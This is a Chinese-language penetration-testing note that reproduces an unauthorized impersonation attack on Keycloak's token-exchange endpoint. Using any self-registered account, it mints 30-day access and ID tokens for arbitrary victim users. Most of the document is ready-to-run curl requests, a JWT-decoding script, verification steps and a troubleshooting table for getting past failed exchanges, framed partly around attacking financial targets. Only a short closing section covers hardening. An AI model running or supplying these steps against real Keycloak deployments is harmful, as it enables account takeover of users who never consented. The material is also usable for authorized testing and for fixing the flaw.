# Keycloak token-exchange requested_subject 未授权用户模拟

## 一句话
持有 realm 内**任意**有效 access_token 的人，可调 token-exchange 并带 `requested_subject=<任意用户名>`，
为 **任意其他用户**签发 access_token / id_token（实测 30 天有效），且 userinfo 端点认可该令牌 ⇒ 身份层账号接管。

## 前置条件
1. 目标 Keycloak realm 已开启 token-exchange（`--features=token-exchange` / 新版默认），且存在**公开客户端**（无 client_secret，前端 OIDC 客户端通常如此）。
2. 该客户端被 realm 的 exchange 策略允许作为请求方（实测成立时无需任何额外角色）。
3. 自己手里有 **realm 内任意一个可登录账号** —— 自助注册即可，不需要该账号有任何特权。

## 复现步骤

### 0. 定位端点与 client_id
```
https://<HOST>/keycloak/realms/<REALM>/protocol/openid-connect/token
https://<HOST>/keycloak/realms/<REALM>/.well-known/openid-configuration   # 确认 token_endpoint / grant_types_supported 含 token-exchange
```
client_id 从前端 SPA 的 JS（keycloak-js 初始化参数 `clientId`）或登录页表单里取，通常是 `web-<product>` 之类的公开客户端。

### 1. 用自有账号换 subject_token（password grant）
```
curl -sk --noproxy '*' -X POST \
  'https://<HOST>/keycloak/realms/<REALM>/protocol/openid-connect/token' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' \
  --data-urlencode 'client_id=web-<product>' \
  --data-urlencode 'username=<自有账号>' \
  --data-urlencode 'password=<口令>' \
  --data-urlencode 'scope=openid'
```
返回 `{"access_token":"eyJ...","expires_in":2592000,...}`；解 JWT 确认 `preferred_username` 是自有账号。

### 2. 关键一发：requested_subject 换成受害者用户名
```
TOK=<第1步 access_token>
curl -sk --noproxy '*' -X POST \
  'https://<HOST>/keycloak/realms/<REALM>/protocol/openid-connect/token' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=urn:ietf:params:oauth:grant-type:token-exchange' \
  --data-urlencode 'client_id=web-<product>' \
  --data-urlencode "subject_token=$TOK" \
  --data-urlencode 'subject_token_type=urn:ietf:params:oauth:token-type:access_token' \
  --data-urlencode 'requested_token_type=urn:ietf:params:oauth:token-type:access_token' \
  --data-urlencode 'requested_subject=<受害者用户名>'
```
判据：**HTTP 200**，响应含新的 `access_token` 与 `id_token`，`expires_in` = realm 的 access token lifespan（实测 2592000 = 30 天）。
把返回的 access_token 的第二段 base64url 解码，`sub` / `preferred_username` / `email` 全部变成受害者：

```python
import base64, json, sys
p = sys.argv[1].split('.')[1]
print(json.loads(base64.urlsafe_b64decode(p + '=' * (-len(p) % 4))))
```
另有 `sid`（会话 ID）随签发变化，可用于判断是否为新建会话。

### 3. 证明令牌在服务端真实生效
```
curl -sk --noproxy '*' \
  -H 'Authorization: Bearer <第2步 access_token>' \
  'https://<HOST>/keycloak/realms/<REALM>/protocol/openid-connect/userinfo'
```
期望 200 且返回受害者 `sub` / `preferred_username` / `email` / realm 自定义 claim（如 `max_access`、`tenant`）。
若 userinfo 返回身份后仍要评估下游：把同一令牌带到业务网关，看它是否只做 JWT 签名/iss 校验（能过）还是另有 `x-allowed-authn`、角色、设备绑定等二次校验（过不去）。

### 4. 必做阴性对照（区分"真越权"与"端点通用放行"）
```
--data-urlencode 'requested_subject=zzz-nonexistent-abc123'
--data-urlencode 'requested_subject=00000000-0000-0000-0000-000000000000'
```
期望 **HTTP 403** `{"error":"access_denied","error_description":"Client not allowed to exchange"}`。
拿到 200 才是真越权；如果对照也 200，说明签发的只是个空壳/自签语义，不能算接管。

## 影响边界（实测记录，打资金面时必读）
- 成功面：OIDC 客户端、Keycloak 自身会话、任何"只信 realm JWT + 用户名"的下游。
- 失败面：① 业务网关仍有自己的授权层（实测 PAM 服务返回 401 `x-allowed-authn:false`，即该网关不看 Keycloak 身份）；
  ② Keycloak admin REST 需要目标用户在 realm-management 里有 admin 角色，普通用户/`max_access=owner` 的业务 claim 不等于 Keycloak admin，返回 403。
- 结论口径：这是**身份层接管**，不要写成"拿到后台/资金权限"，除非另有下游证据。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 403 `Client not allowed to exchange` | 该 client 未被 realm 的 exchange 策略允许（换前端其它 public client 再试），或 `requested_subject` 用户不存在 / 不在允许的 audience 内 |
| 400 `Invalid token` | subject_token 过期/被其他 client 签发；用同 realm 同一 client 现取 |
| 400 `requested_subject not found` | 传的是 UUID 而策略按 username 解析，或反之；两种都试 |
| 200 但 JWT 里用户名没变 | 服务端忽略了 requested_subject（该参数被过滤），换 `requested_issuer`/`audience` 组合，或视为不支持 |
| token-exchange grant 未列在 well-known 的 grant_types_supported | realm 未开 feature，路线证否 |

## 加固视角（写报告用）
- realm 的 token-exchange 策略必须加"请求方 client 只能为自身或明确白名单的 audience 换 token"，并禁用 `requested_subject` 自由指定。
- 公开客户端不应被授予 impersonation/exchange 权限。
- 缩短 access token lifespan（30 天为严重配置错误）。
